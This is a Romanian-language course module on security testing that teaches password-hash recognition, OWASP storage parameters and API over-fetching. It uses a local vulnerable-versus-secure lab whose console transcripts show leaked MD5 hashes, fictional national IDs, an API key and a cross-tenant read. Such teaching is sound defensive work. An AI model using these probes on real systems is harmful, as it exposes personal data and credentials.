# Sesiunea 7: Criptografie Practică, Protecția Datelor (PII), Business Logic & SSRF

<div style="display: flex; gap: 12px; flex-wrap: wrap; margin: 1.5rem 0 0.5rem 0;">
  <a href="/pdfs/sessions/security-testing-owasp/session-7.pdf" class="download-btn" target="_blank" rel="noopener noreferrer"><svg viewBox="0 0 24 24"><path d="M5 20h14v-2H5v2zm0-10h4V4h6v6h4l-7 7-7-7z"/></svg>Vizualizează suportul de curs (PDF)</a>
  <a href="https://github.com/gdatcu/qualiadept-security-testing-owasp" class="download-btn" target="_blank" rel="noopener noreferrer"><svg viewBox="0 0 24 24"><path d="M12 2A10 10 0 0 0 2 12c0 4.42 2.87 8.17 6.84 9.5.5.08.66-.23.66-.5v-1.69c-2.77.6-3.36-1.34-3.36-1.34-.46-1.16-1.11-1.47-1.11-1.47-.91-.62.07-.6.07-.6 1 .07 1.53 1.03 1.53 1.03.87 1.52 2.34 1.07 2.91.83.09-.65.35-1.09.63-1.34-2.22-.25-4.55-1.11-4.55-4.92 0-1.11.38-2 1.03-2.71-.1-.25-.45-1.29.1-2.64 0 0 .84-.27 2.75 1.02.79-.22 1.65-.33 2.5-.33.85 0 1.71.11 2.5.33 1.91-1.29 2.75-1.02 2.75-1.02.55 1.35.2 2.39.1 2.64.65.71 1.03 1.6 1.03 2.71 0 3.82-2.34 4.66-4.57 4.91.36.31.69.92.69 1.85V21c0 .27.16.59.67.5C19.14 20.16 22 16.42 22 12A10 10 0 0 0 12 2z"/></svg>Laborator FinPulse pe GitHub</a>
</div>

Până acum ai testat „ușile” aplicației: header-ele (S2), autentificarea (S3), autorizarea (S4), injecțiile pe server (S5) și pe client (S6). În Sesiunea 7 te uiți la trei clase de probleme care trec aproape mereu de scanere, pentru că nu au nicio „semnătură” evidentă în trafic: **datele care pleacă de pe server deși nu trebuiau** (parole stocate slab, PII în răspunsuri, secrete în URL-uri și în log-uri), **regulile de business încălcate** (un preț trimis de client, o aprobare sărită, două retrageri simultane din același sold) și **serverul păcălit să facă cereri în locul atacatorului** (SSRF), până la credențialele cloud ale aplicației. Niciuna nu cere un payload exotic. Toate cer gândirea de tester: „ce presupune codul și cum încalc presupunerea?”.

**La finalul acestei sesiuni vei putea:**

- să deosebești **codarea**, **hash-ul** și **criptarea** și să recunoști într-un răspuns sau într-o bază de date formatul unui hash de parolă (MD5, SHA-1, bcrypt, Argon2id, PBKDF2);
- să auditezi **stocarea parolelor** după recomandările OWASP actuale (Argon2id, scrypt, bcrypt, PBKDF2, parametri minimi, salt, pepper) și să explici de ce MD5 fără salt este echivalentul unei parole în clar;
- să găsești **over-fetching-ul** (API3:2023) și scurgerile de **PII** în răspunsuri, exporturi, cache și log-uri și să propui un DTO minimal;
- să verifici unde ajung **secretele trimise în URL** (istoric, proxy, `Referer`, log-uri de acces) și dacă log-urile maschează datele sensibile (A09);
- să testezi **invarianții de business**: prețul calculat pe server, cantitățile valide, **mașina de stări** a unei comenzi, sumele negative și zecimalele;
- să demonstrezi o **condiție de cursă TOCTOU** cu cereri paralele controlate și să verifici remedierea (operație atomică, `Idempotency-Key`);
- să testezi **SSRF** pe webhook-uri și pe previzualizarea link-urilor: loopback în mai multe scrieri, rețele private, `file://`, redirect-uri și serviciul de metadata cloud `169.254.169.254`;
- să scrii rapoartele QualiAdept și testele Playwright de regresie pentru fiecare problemă.

::: danger ⚖️ Doar pe medii autorizate
Toate cererile din această sesiune merg **exclusiv** către laboratorul FinPulse local (`http://localhost:3000` vulnerabil, `http://localhost:3001` securizat). Trei reguli în plus față de sesiunile anterioare: (1) **testele de concurență** se fac cu cel mult 5–10 cereri simultane, niciodată cu „flood-uri” (scriptul `parallel` din laborator refuză mai mult de 10); (2) **SSRF-ul** se testează doar pe destinații care îți aparțin: laboratorul nu iese niciodată în rețea, iar serviciul de metadata, cheile AWS și pagina „externă” sunt **simulate**; (3) datele personale (CNP, telefon, IBAN) din laborator sunt **fictive**, dar în rapoarte le maschezi ca și cum ar fi reale. Pe un sistem real, un CNP sau o cheie API găsite în timpul testării se raportează și nu se folosesc mai departe.
:::

> 💡 Știai că? Cele trei teme ale sesiunii au „migrat” în OWASP Top 10:2025. **A02:2021 Cryptographic Failures** a devenit **A04:2025**, **A04:2021 Insecure Design** a devenit **A06:2025**, iar **A10:2021 SSRF** nu mai are categorie proprie: a fost inclus în **A01:2025 Broken Access Control**. Păstrăm numerotarea 2021 a programei (cea de pe platformă) și notăm de fiecare dată echivalentul 2025. Toate cererile marcate cu promptul `qa@finpulse-lab:~$` sunt scripturile din `examples/s7/` ale laboratorului, rulate în ambele moduri.

## Capitolul 1: Criptografia pentru tester: ce verifici, nu ce implementezi 🔐

::: info 🧠 Perspectivă
Nu trebuie să știi să implementezi AES sau să demonstrezi teoreme despre curbe eliptice ca să testezi criptografia unei aplicații. Dezvoltatorii nici nu ar trebui să o implementeze: folosesc biblioteci verificate. Greșelile reale sunt aproape întotdeauna de **utilizare**: algoritmul potrivit pentru altă problemă (criptare în loc de hash pentru parole), un algoritm rapid acolo unde trebuie unul lent, o cheie scrisă în cod, date sensibile care nu trebuiau păstrate deloc. În cursul de Linux ai folosit `sha256sum` ca să verifici integritatea unui fișier descărcat, iar în cursul de Python ai văzut modulul `hashlib`. Aici întrebarea se schimbă: **este operația potrivită pentru datele respective?**
:::

### 1.1 Trei operații pe care le confundă aproape toată lumea

![Fig. 1 — Codare, hash, criptare: trei operații cu scopuri diferite](/images/sessions/security-testing-owasp/sec_s7/fig01_encode_hash_encrypt.png)
<span class="image-caption">**Fig. 1** — Codare, hash, criptare: trei operații cu scopuri diferite:</span>

- **Codarea** (Base64, URL encoding, hex) schimbă doar **forma** datelor, ca să poată fi transportate. Oricine o inversează, fără nicio cheie. `QWxwaGEjMjAyNg==` nu este „criptat”, este `Alpha#2026` scris altfel.
- **Hash-ul** (SHA-256, MD5, Argon2id) este o funcție **într-un singur sens**: din aceeași intrare obții mereu aceeași amprentă de lungime fixă, dar din amprentă nu poți calcula intrarea. Îl folosești pentru **integritate** (fișierul nu s-a schimbat) și, în varianta lentă și cu salt, pentru **verificarea parolelor**.
- **Criptarea** (AES-GCM, ChaCha20-Poly1305, RSA-OAEP) este **reversibilă cu o cheie**. O folosești pentru date pe care trebuie să le citești din nou: un IBAN, un document, un token de acces la un serviciu terț.
- **Concluzia pentru tester:** parolele se **hash-uiesc** (lent, cu salt), datele pe care aplicația trebuie să le afișeze din nou se **criptează** (cu chei gestionate separat), iar codarea nu protejează nimic. Orice altă combinație este un bug de design.

| Ce găsești | Ce înseamnă | Clasificare |
|---|---|---|
| Parolă în clar sau în Base64 în baza de date, în log-uri sau într-un e-mail | stocare fără nicio protecție | A02:2021 / A04:2025 · CWE-256, CWE-261 |
| Hash MD5/SHA-1/SHA-256 fără salt pentru parole | „protecție” care se sparge cu dicționare în minute | CWE-916, CWE-759 |
| Parole „criptate” reversibil (AES, 3DES) cu o cheie în aplicație | cine are cheia are toate parolele (Adobe 2013, Bonus) | CWE-257 |
| Date personale trimise sau păstrate fără nevoie | încalcă minimizarea datelor (GDPR art. 5) | CWE-359, API3:2023 |
| Chei sau secrete în cod, în URL, în log-uri | secretul nu mai este secret | CWE-798, CWE-598, CWE-532 |

### 1.2 Unde trăiesc datele: în tranzit, în repaus, în uz

![Fig. 2 — Stările datelor și controalele pe care le verifică testerul](/images/sessions/security-testing-owasp/sec_s7/fig02_data_states.png)
<span class="image-caption">**Fig. 2** — Stările datelor și controalele pe care le verifică testerul:</span>

- **În tranzit**: între browser și server, între server și bază de date, între microservicii. Controlul principal este **TLS** (HTTPS, cu HSTS, verificat în Sesiunea 2). Testerul verifică și canalele uitate: un webhook trimis pe `http://`, un SMTP fără STARTTLS, un health-check intern care trimite token-uri în clar.
- **În repaus**: baza de date, backup-urile, fișierele încărcate, exporturile CSV, log-urile, cache-urile. Controalele sunt **minimizarea** (nu păstrezi ce nu-ți trebuie), **hash-ul** pentru parole, **criptarea** pentru câmpurile sensibile și **gestiunea cheilor** (cheile stau într-un vault sau KMS, nu lângă date).
- **În uz**: datele afișate în UI, ținute în memoria browserului, puse în `localStorage`, trimise în răspunsurile API. Aici apar cele mai multe scurgeri găsite de QA: un răspuns care conține mai mult decât afișează ecranul.
- **Concluzia:** pentru fiecare tip de date din FinPulse te întrebi în ce stare se află și ce control o protejează în acea stare. Lipsa oricărui control pe oricare stare este un finding.

### 1.3 Clasificarea datelor FinPulse

Înainte să cauți scurgeri, stabilește ce înseamnă „sensibil” pentru aplicația testată. Tabelul de mai jos este clasificarea pe care o folosim în laborator; în proiectele reale o găsești (sau o ceri) în politica de clasificare a companiei și în registrul GDPR.

| Clasă | Exemple în FinPulse | Unde are voie să apară | Ce verifici |
|---|---|---|---|
| Publică | numele planurilor, prețurile din catalog | oriunde | nimic special |
| Internă | `displayName`, rolul, id-ul utilizatorului | în aplicație, pentru utilizatorii aceluiași tenant | izolarea între tenanți (S4) |
| Confidențială (PII) | e-mail, telefon, **CNP**, IBAN, limita de credit | doar pentru titular și pentru rolurile care au nevoie, mascată în rest | over-fetching, exporturi, log-uri, cache |
| Secretă | **hash-ul parolei**, **cheia API**, token-urile, secretul JWT, cheile de criptare | **niciodată** în răspunsuri, URL-uri, log-uri sau în UI | absența totală din orice ieșire |

Regula practică: un câmp din clasa „Secretă” care apare **în orice răspuns HTTP** este automat un bug de severitate mare, indiferent cine îl primește. Un câmp „Confidențial” este un bug dacă ajunge la cineva care nu are nevoie de el.

::: tip 💡 Analogia QualiAdept: plicul, sigiliul și cartea poștală
Codarea este o **carte poștală** scrisă cu alt alfabet: oricine o citește dacă știe alfabetul. Criptarea este un **plic sigilat** care se deschide doar cu cheia potrivită: util pentru scrisori pe care destinatarul trebuie să le citească. Hash-ul parolei este **amprenta digitală** a expeditorului: poți verifica dacă cel din fața ta este aceeași persoană, dar nu poți reconstrui persoana din amprentă. Iar un hash rapid fără salt este o amprentă pe care oricine o poate falsifica în câteva secunde, pentru că a calculat dinainte amprentele tuturor celor din oraș.
:::

![Foto 1 — Mașina de criptare Lorenz SZ42, expusă la The National Museum of Computing (Bletchley Park)](/images/sessions/security-testing-owasp/photos/sec_s7_lorenz.jpg)
<span class="image-caption">**Foto 1** — Mașina de criptare Lorenz SZ42, expusă la The National Museum of Computing de la Bletchley Park. Germania o folosea pentru mesajele Înaltului Comandament; criptanaliștii britanici au spart-o fără să fi văzut vreodată mașina, pornind de la o greșeală de operare: același mesaj retransmis cu aceeași cheie. Și astăzi, criptografia cade aproape mereu prin felul în care e folosită, nu prin algoritm. Sursa: Farai Gandiya, Wikimedia Commons, licență CC0 (dedicare în domeniul public) (https://commons.wikimedia.org/wiki/File:Lorenz_SZ42.jpg).</span>

### 1.4 Ce verifică testerul, pe scurt (WSTG)

| WSTG | Test | Exemplu FinPulse | Unde în sesiune |
|---|---|---|---|
| WSTG-CRYP-01 | TLS slab sau lipsă | HSTS, redirect HTTP→HTTPS (S2) | S2 cap. 3 |
| WSTG-CRYP-03 | date sensibile pe canale necriptate | webhook-uri pe `http://`, chei în URL | cap. 4 |
| WSTG-CRYP-04 | criptografie slabă | MD5 fără salt pentru parole | cap. 2 |
| WSTG-ATHN-07 / ASVS V6 | politica și stocarea parolelor | lungime minimă 12, liste de parole compromise | cap. 2 |
| WSTG-INFO-05 / API3:2023 | informații scăpate în conținut și răspunsuri | `passwordHash`, `cnp`, `apiKey` în `GET /users/:id` | cap. 3 |
| ASVS 5.0 V11 / V14 / V16 | criptografie, protecția datelor, logging | algoritmi, minimizare, mascare în log-uri | cap. 1–4 |

> 💡 Știai că? ASVS 5.0 (mai 2025) a reorganizat complet standardul în 17 capitole; pentru sesiunea de azi contează **V11 Cryptography**, **V14 Data Protection** și **V16 Security Logging and Error Handling**, plus **V2 Validation and Business Logic** pentru capitolele 5 și 6. Când citezi o cerință ASVS într-un raport, citează și versiunea: numerotarea din 4.0.3 nu mai corespunde.

## Capitolul 2: Stocarea parolelor: de la MD5 la Argon2id 🔑

::: info 🧠 Perspectivă
În Sesiunea 3 ai testat autentificarea „din afară”: mesaje de eroare, rate limiting, resetarea parolei. Acum întrebarea este ce se întâmplă **după** ce baza de date ajunge la atacator, printr-o injecție SQL (S5), un backup uitat sau un angajat nemulțumit. Răspunsul depinde aproape în întregime de un singur detaliu de implementare: algoritmul cu care au fost stocate parolele. Diferența dintre MD5 și Argon2id este diferența dintre „toate parolele simple sparte până la prânz” și „atacul nu merită efortul”.
:::

### 2.1 De ce un hash rapid este o idee proastă pentru parole

Funcțiile MD5, SHA-1 și SHA-256 au fost proiectate să fie **rapide**: un GPU obișnuit calculează miliarde de hash-uri MD5 pe secundă. Pentru integritatea fișierelor e o calitate; pentru parole e un defect, pentru că atacatorul care are hash-urile încearcă la fel de repede toate parolele dintr-un dicționar. Trei mecanisme schimbă situația:

- **Salt-ul**: o valoare aleatoare, unică pentru fiecare utilizator, adăugată parolei înainte de hash și stocată lângă hash. Două conturi cu aceeași parolă au hash-uri complet diferite, iar tabelele precalculate (*rainbow tables*) devin inutile: atacatorul trebuie să spargă fiecare cont separat.
- **Factorul de cost** (*work factor*): numărul de iterații sau cantitatea de memorie pe care o cere un singur calcul. Un login durează câteva zeci de milisecunde în plus pentru utilizator, dar fiecare încercare a atacatorului costă la fel de mult.
- **Funcțiile „memory-hard”** (Argon2id, scrypt): cer și multă memorie pentru fiecare calcul, ceea ce face atacul pe GPU-uri și pe hardware specializat mult mai scump.
- **Pepper-ul** (opțional, apărare în adâncime): un secret comun, păstrat **în afara bazei de date** (vault, HSM), adăugat parolei înainte de hash. Dacă scapă doar baza de date, hash-urile nu pot fi atacate fără pepper.

![Foto 2 — Cristale de sare, de aproape](/images/sessions/security-testing-owasp/photos/sec_s7_salt.jpg)
<span class="image-caption">**Foto 2** — Cristale de sare, de aproape. Niciun cristal nu seamănă cu altul: exact proprietatea pe care o vrei de la salt-ul unei parole. Fără salt, aceeași parolă produce mereu aceeași amprentă, iar atacatorul o recunoaște instantaneu în orice bază de date furată. Sursa: Nate Steiner, Wikimedia Commons, licență CC0 (dedicare în domeniul public) (https://commons.wikimedia.org/wiki/File:Salt-crystals.jpg).</span>

### 2.2 Cum recunoști algoritmul după format

Nu ai nevoie de acces la cod: formatul hash-ului îți spune aproape tot. Îl vezi în baza de date de test, într-un dump de staging, într-un export sau, ca în FinPulse vulnerabil, chiar într-un răspuns API.

![Fig. 3 — Anatomia unui hash de parolă: MD5 față de Argon2id](/images/sessions/security-testing-owasp/sec_s7/fig03_hash_anatomy.png)
<span class="image-caption">**Fig. 3** — Anatomia unui hash de parolă: MD5 față de Argon2id:</span>

- **MD5**: 32 de caractere hexazecimale, fără niciun prefix și fără salt. Aceeași parolă dă mereu `bda3b026749ad92d716dc09e775a8369` (MD5-ul parolei de laborator `Alpha#2026`).
- **Argon2id** în formatul PHC: `$argon2id$v=19$m=19456,t=2,p=1$<salt>$<hash>`. Prefixul spune algoritmul, `v=19` versiunea, `m` memoria în KiB, `t` iterațiile, `p` paralelismul; urmează salt-ul și hash-ul, în Base64.
- **bcrypt**: `$2b$12$` + 22 de caractere de salt + 31 de hash, 60 de caractere în total; `12` este factorul de cost (2¹² iterații).
- **Concluzia:** un hash fără prefix, de lungime 32/40/64 hex, este aproape sigur MD5/SHA-1/SHA-256 simplu. Două conturi cu aceeași parolă și **același** hash înseamnă lipsa salt-ului: finding confirmat fără niciun calcul.

| Format observat | Lungime | Algoritm probabil | Verdict |
|---|---|---|---|
| `5f4dcc3b5aa765d61d8327deb882cf99` | 32 hex | MD5 | ❌ inacceptabil |
| `5baa61e4c9b93f3f0682250b6cf8331b7ee68fd8` | 40 hex | SHA-1 | ❌ inacceptabil |
| 64 hex | 64 | SHA-256 simplu | ❌ inacceptabil pentru parole |
| `$2b$12$…` | 60 | bcrypt, cost 12 | ✅ acceptat (sisteme existente, cost ≥ 10) |
| `$argon2id$v=19$m=19456,t=2,p=1$…` | variabil | Argon2id | ✅ recomandat |
| `pbkdf2_sha256$600000$…` (stil Django) | variabil | PBKDF2-HMAC-SHA256 | ✅ dacă este nevoie de FIPS-140, cu ≥ 600 000 iterații |

### 2.3 Ce recomandă OWASP astăzi

Recomandările din **OWASP Password Storage Cheat Sheet** (verificate pentru acest curs) sunt, pe scurt:

| Algoritm | Parametri minimi recomandați | Când |
|---|---|---|
| **Argon2id** | 19 MiB memorie (`m=19456`), 2 iterații (`t=2`), paralelism 1 (`p=1`) | prima alegere |
| **scrypt** | cost CPU/memorie 2¹⁷, block size 8, paralelism 1 | dacă Argon2id nu este disponibil |
| **bcrypt** | work factor ≥ 10; parola este limitată la 72 de octeți | sisteme existente |
| **PBKDF2** | ≥ 600 000 iterații, HMAC-SHA-256 | când este cerută conformitatea FIPS-140 |

![Fig. 4 — Costul unei încercări de ghicire: de ce algoritmii lenți schimbă economia atacului](/images/sessions/security-testing-owasp/sec_s7/fig04_guess_cost.png)
<span class="image-caption">**Fig. 4** — Costul unei încercări de ghicire: de ce algoritmii lenți schimbă economia atacului:</span>

- Axa verticală este **logaritmică**: fiecare treaptă înseamnă de zece ori mai mult. Valorile sunt **ordine de mărime ilustrative** pentru un singur GPU modern, nu măsurători; scopul este comparația.
- MD5 și SHA-256 permit miliarde de încercări pe secundă: un dicționar de 10 milioane de parole este parcurs într-o fracțiune de secundă, pentru **toate** conturile deodată dacă lipsește salt-ul.
- bcrypt cu cost 12 și Argon2id cu parametrii OWASP coboară la ordinul sutelor sau miilor de încercări pe secundă, iar salt-ul obligă atacatorul să o ia de la capăt pentru fiecare cont.
- **Concluzia:** nu poți face o parolă slabă „de nespart”, dar poți face atacul de sute de mii de ori mai scump. Exact asta verifici când auditezi stocarea.

FinPulse **securizat** folosește chiar profilul minim OWASP: Argon2id cu `m=19456,t=2,p=1` și salt aleator de 16 octeți pentru fiecare utilizator (fișierul `lab/src/passwords.js`). FinPulse **vulnerabil** folosește MD5 hex fără salt.

### 2.4 Laborator: auditul stocării parolelor

Laboratorul are o rută de audit, rezervată administratorului, care descrie algoritmul folosit pentru fiecare cont (`GET /api/v1/admin/password-audit`). Pe un proiect real, informația vine din baza de date de staging, din documentația de arhitectură sau din codul de autentificare. Comparăm și cu MD5-ul calculat local, ca să vedem că hash-ul din răspuns este chiar parola, fără salt.

::: info 🧪 Laborator FinPulse: stocarea parolelor, vulnerabil vs. securizat
```console
qa@finpulse-lab:~$ ADMIN=$(login admin@alpha.finpulse.test 'Admin#2026')

qa@finpulse-lab:~$ TOKEN=$ADMIN api GET /api/v1/admin/password-audit "" ".[]"
HTTP 200 {"userId":1001,"email":"alice@alpha.finpulse.test","algorithm":"md5","salted":f
alse}
{"userId":1002,"email":"admin@alpha.finpulse.test","algorithm":"md5","salted":false}
{"userId":1003,"email":"vera@alpha.finpulse.test","algorithm":"md5","salted":false}
{"userId":2001,"email":"bob@beta.finpulse.test","algorithm":"md5","salted":false}


qa@finpulse-lab:~$ VERA=$(login vera@alpha.finpulse.test 'Viewer#2026')

qa@finpulse-lab:~$ TOKEN=$VERA api GET /api/v1/admin/password-audit "" \
  "{error,message}"
HTTP 403 {"error":"forbidden","message":"Insufficient permissions"}


qa@finpulse-lab:~$ TOKEN=$(login alice@alpha.finpulse.test 'Alpha#2026')

qa@finpulse-lab:~$ api GET /api/v1/users/1001 "" ".passwordHash"
HTTP 200 "bda3b026749ad92d716dc09e775a8369"


qa@finpulse-lab:~$ printf '%s' 'Alpha#2026' | md5sum
bda3b026749ad92d716dc09e775a8369  -
```

Aceleași cereri pe modul securizat:

```console
qa@finpulse-lab:~$ ADMIN=$(login admin@alpha.finpulse.test 'Admin#2026')

qa@finpulse-lab:~$ TOKEN=$ADMIN api GET /api/v1/admin/password-audit "" ".[]"
HTTP 200 {"userId":1001,"email":"alice@alpha.finpulse.test","algorithm":"argon2id","salt
ed":true,"params":"m=19456,t=2,p=1"}
{"userId":1002,"email":"admin@alpha.finpulse.test","algorithm":"argon2id","salted":true,
"params":"m=19456,t=2,p=1"}
{"userId":1003,"email":"vera@alpha.finpulse.test","algorithm":"argon2id","salted":true,"
params":"m=19456,t=2,p=1"}
{"userId":2001,"email":"bob@beta.finpulse.test","algorithm":"argon2id","salted":true,"pa
rams":"m=19456,t=2,p=1"}


qa@finpulse-lab:~$ VERA=$(login vera@alpha.finpulse.test 'Viewer#2026')

qa@finpulse-lab:~$ TOKEN=$VERA api GET /api/v1/admin/password-audit "" \
  "{error,message}"
HTTP 403 {"error":"forbidden","message":"Insufficient permissions"}


qa@finpulse-lab:~$ TOKEN=$(login alice@alpha.finpulse.test 'Alpha#2026')

qa@finpulse-lab:~$ api GET /api/v1/users/1001 "" ".passwordHash"
HTTP 200 null


qa@finpulse-lab:~$ printf '%s' 'Alpha#2026' | md5sum
bda3b026749ad92d716dc09e775a8369  -
```

- **Auditul ca admin:** în vulnerabil, toate cele patru conturi au `"algorithm":"md5","salted":false`. În securizat, fiecare are `"algorithm":"argon2id","salted":true,"params":"m=19456,t=2,p=1"`.
- **Auditul ca viewer (Vera):** `403 Insufficient permissions` în ambele moduri. Ruta de audit este ea însăși sensibilă și este protejată corect.
- **Hash-ul din `GET /users/1001`:** în vulnerabil, răspunsul conține `passwordHash` și valoarea este **identică** cu `md5sum` calculat local pe `Alpha#2026`. Am confirmat două bug-uri dintr-o dată: stocare fără salt (orice parolă comună se găsește instantaneu în tabele precalculate) și expunerea hash-ului în API (Capitolul 3). În securizat, câmpul nu mai apare în răspuns (`null`).
- **Ce nu ai voie să faci:** să încerci „spargerea” hash-urilor unui sistem real cu Hashcat sau John the Ripper fără o autorizare scrisă explicită. În laborator nici nu e nevoie: comparația cu MD5-ul calculat local este dovada completă.
:::

### 2.5 Testele de stocare pe care le faci fără acces la baza de date

Ca tester ai de cele mai multe ori doar interfața și API-ul. Există totuși semnale clare, observabile din afară:

| Test black-box | Semnal de problemă | Ce indică |
|---|---|---|
| „Am uitat parola” îți trimite **parola actuală** pe e-mail | aplicația poate citi parola | stocare în clar sau criptare reversibilă (CWE-257) |
| Parola de 80 de caractere funcționează și cu primele 72 + altceva la final | bcrypt fără pre-hash sau trunchiere silențioasă | limita de 72 de octeți a bcrypt, nedocumentată |
| Parola de 10 000 de caractere blochează login-ul câteva secunde | cost aplicat pe orice lungime | risc de DoS; cere o lungime maximă rezonabilă (de ex. 128) |
| Login-ul unui cont inexistent este mult mai rapid decât cu parolă greșită | hash-ul se calculează doar pentru conturile existente | enumerare prin timp (S3); FinPulse securizat calculează un hash „dummy” |
| Câmpul „indiciu pentru parolă” este afișat sau exportat | indiciul trădează parola | Adobe 2013 (Bonus) |
| Parolele `Password123!` sau `Alpha#2026` sunt acceptate la schimbare | lipsește verificarea parolelor compromise | ASVS V6; FinPulse securizat le respinge (S3) |

::: warning 🕵️ Ochiul de Tester: Două conturi, aceeași parolă
Cel mai simplu și mai convingător test de stocare se face pe staging, cu acordul echipei: creezi **două conturi cu exact aceeași parolă** și ceri dezvoltatorului (sau citești tu, dacă ai acces) cele două valori din tabela `users`. Dacă sunt identice, salt-ul lipsește și ai un finding de severitate mare fără să fi „spart” nimic. Dacă sunt diferite, verifici prefixul și parametrii. Notează în raport și **cum** ai obținut valorile (export de staging, interogare făcută de DBA), ca să fie reproductibil, și nu copia niciodată hash-uri reale de producție în tichete.
:::

::: info 🧪 Exercițiu de reflexie
O echipă îți spune: „Parolele sunt în siguranță, le criptăm cu AES-256, cel mai puternic algoritm”. Formulează în trei fraze, pentru un Product Owner, de ce criptarea reversibilă este mai slabă decât un hash lent cu salt pentru parole și ce întrebare pui imediat despre cheie. Gândește-te la incidentul Adobe din Capitolul Bonus.
:::

## Capitolul 3: PII și over-fetching: răspunsul care spune prea mult 📇

::: info 🧠 Perspectivă
În Sesiunea 4 ai testat dacă un utilizator poate accesa un **obiect** care nu îi aparține (BOLA). Acum testezi **proprietățile** obiectului: chiar și când utilizatorul are voie să vadă înregistrarea, are voie să vadă **toate câmpurile** ei? OWASP API Security Top 10:2023 a unit două probleme vechi sub același nume, **API3:2023 Broken Object Property Level Authorization (BOPLA)**: *excessive data exposure* (serverul trimite câmpuri pe care clientul nu le afișează) și *mass assignment* (clientul trimite câmpuri pe care nu are voie să le modifice, S4). Prima este tema acestui capitol.
:::

### 3.1 Ce este PII și de ce contează minimizarea

**PII** (*Personally Identifiable Information*) înseamnă orice informație care identifică direct sau indirect o persoană: nume, e-mail, telefon, adresă, **CNP**, IBAN, adresa IP, identificatorii de dispozitiv. GDPR folosește termenul mai larg „date cu caracter personal” și cere, la articolul 5, **minimizarea datelor**: prelucrezi doar ce este necesar scopului. Pentru un tester, principiul se traduce într-o regulă verificabilă:

> **Fiecare câmp dintr-un răspuns trebuie justificat de ecranul sau de clientul care îl folosește.** Un câmp pe care nu îl afișează nimeni este, în cel mai bun caz, risipă, iar în cel mai rău caz o scurgere.

CNP-ul merită o mențiune specială: în România este un identificator național cu regim strict (codifică data nașterii, sexul și județul) și se prelucrează doar când există o bază legală clară. Un CNP care apare într-un răspuns API pentru profilul afișat în colțul ecranului este un finding, chiar și pentru propriul utilizator.

### 3.2 Over-fetching: ce trimite serverul față de ce afișează UI-ul

![Fig. 5 — Over-fetching: înregistrarea completă din baza de date vs. DTO-ul de răspuns](/images/sessions/security-testing-owasp/sec_s7/fig05_overfetching_dto.png)
<span class="image-caption">**Fig. 5** — Over-fetching: înregistrarea completă din baza de date vs. DTO-ul de răspuns:</span>

- În stânga, **înregistrarea internă** a utilizatorului: are tot ce îi trebuie serverului, inclusiv `passwordHash`, `cnp`, `apiKey`, `tokenVersion`.
- În mijloc, modul **vulnerabil**: controller-ul face `res.json(user)`, deci trimite obiectul întreg. UI-ul afișează doar numele, iar restul „se vede” doar în DevTools. Mulți dezvoltatori consideră asta inofensiv, pentru că „oricum nu apare pe ecran”.
- În dreapta, modul **securizat**: un **DTO** (*Data Transfer Object*) explicit cu trei câmpuri (`id`, `displayName`, `role`), construit printr-o listă de câmpuri permise (*allowlist*), nu prin ștergerea câmpurilor interzise (*denylist*).
- **Concluzia:** filtrarea „în frontend” nu protejează nimic. Testul se face pe răspunsul brut (DevTools → Network → Response, `curl`, Postman), nu pe ecran.

> 💡 Știai că? Regula „allowlist, nu denylist” este cea mai importantă din capitol. Un denylist (`delete user.passwordHash`) uită inevitabil câmpul adăugat luna viitoare (`mfaSecret`, `resetToken`). Un allowlist trimite doar ce a fost aprobat explicit; un câmp nou nu ajunge în răspuns până nu îl adaugă cineva conștient.

### 3.3 Laborator: `GET /users/:id`, propriul cont și alt tenant

Laboratorul folosește helper-ul `api` din `examples/s7/tools/s7_lib.sh`: trimite cererea cu tokenul din `$TOKEN` și afișează `HTTP <cod>` urmat de corpul JSON compact, opțional filtrat cu `jq`. Codul complet al helper-ului este în secțiunea 6.2 și în arhiva sesiunii; echivalentul „brut” al primei cereri este `curl -s http://localhost:3000/api/v1/users/1001 -H "Authorization: Bearer $TOKEN" | jq keys`.

::: info 🧪 Laborator FinPulse: over-fetching, vulnerabil vs. securizat
```console
qa@finpulse-lab:~$ TOKEN=$(login alice@alpha.finpulse.test 'Alpha#2026')

qa@finpulse-lab:~$ api GET /api/v1/users/1001 "" "keys"
HTTP 200 ["alias","apiKey","cnp","creditLimit","displayName","email","id","isVerified","
passwordHash","phone","role","tenantId","tokenVersion"]


qa@finpulse-lab:~$ api GET /api/v1/users/1001 "" \
  "{displayName, cnp, apiKey, creditLimit} | with_entries(select(.value != null))"
HTTP 200 {"displayName":"Alice Popescu","cnp":"2900101000017","apiKey":"fpk_alpha_1001_5
c2e9a71d4","creditLimit":5000}


qa@finpulse-lab:~$ api GET /api/v1/users/2001 "" \
  "{id, email, tenantId, cnp, error, message} | with_entries(select(.value != null))"
HTTP 200 {"id":2001,"email":"bob@beta.finpulse.test","tenantId":"t-beta","cnp":"18809090
00041"}
```

Aceleași cereri pe modul securizat:

```console
qa@finpulse-lab:~$ TOKEN=$(login alice@alpha.finpulse.test 'Alpha#2026')

qa@finpulse-lab:~$ api GET /api/v1/users/1001 "" "keys"
HTTP 200 ["displayName","id","role"]


qa@finpulse-lab:~$ api GET /api/v1/users/1001 "" \
  "{displayName, cnp, apiKey, creditLimit} | with_entries(select(.value != null))"
HTTP 200 {"displayName":"Alice Popescu"}


qa@finpulse-lab:~$ api GET /api/v1/users/2001 "" \
  "{id, email, tenantId, cnp, error, message} | with_entries(select(.value != null))"
HTTP 404 {"error":"not_found","message":"Resource not found"}
```

- **Cheile răspunsului:** în vulnerabil, `GET /users/1001` întoarce 13 câmpuri, printre care `passwordHash`, `cnp`, `apiKey`, `creditLimit`, `isVerified`, `tokenVersion`. În securizat, exact trei: `displayName`, `id`, `role`.
- **Valorile sensibile:** în vulnerabil vezi CNP-ul fictiv al Alicei și **cheia ei API** (`fpk_alpha_1001_…`). O cheie API este un secret de autentificare: cine o are poate apela API-ul ca Alice, cu header-ul `X-API-Key` (Capitolul 4).
- **Alt tenant:** în vulnerabil, Alice citește și utilizatorul `2001` (Bob, Org Beta), cu e-mail, tenant și CNP: over-fetching **plus** BOLA (S4). În securizat, `404 Resource not found`, conform politicii FinPulse „alt tenant → 404”.
- **Cel mai grav scenariu:** Alice, analist, cere `GET /users/1002` și primește **cheia API a administratorului**. Cu ea devine administrator. Așa ajunge un bug „de afișare” la severitatea High din raportul de mai jos.
:::

### 3.4 Unde mai scapă PII, în afară de răspunsurile API

| Canal | Ce cauți | Cum testezi |
|---|---|---|
| Exporturi CSV/PDF | coloane în plus (CNP, IBAN complet), exporturi pentru alt tenant | descarci exportul ca fiecare rol și compari coloanele (S4: `POST /admin/export`) |
| Mesaje de eroare | e-mailuri, id-uri interne, valori introduse de alți utilizatori | provoci erori (S2) și cauți PII în corp |
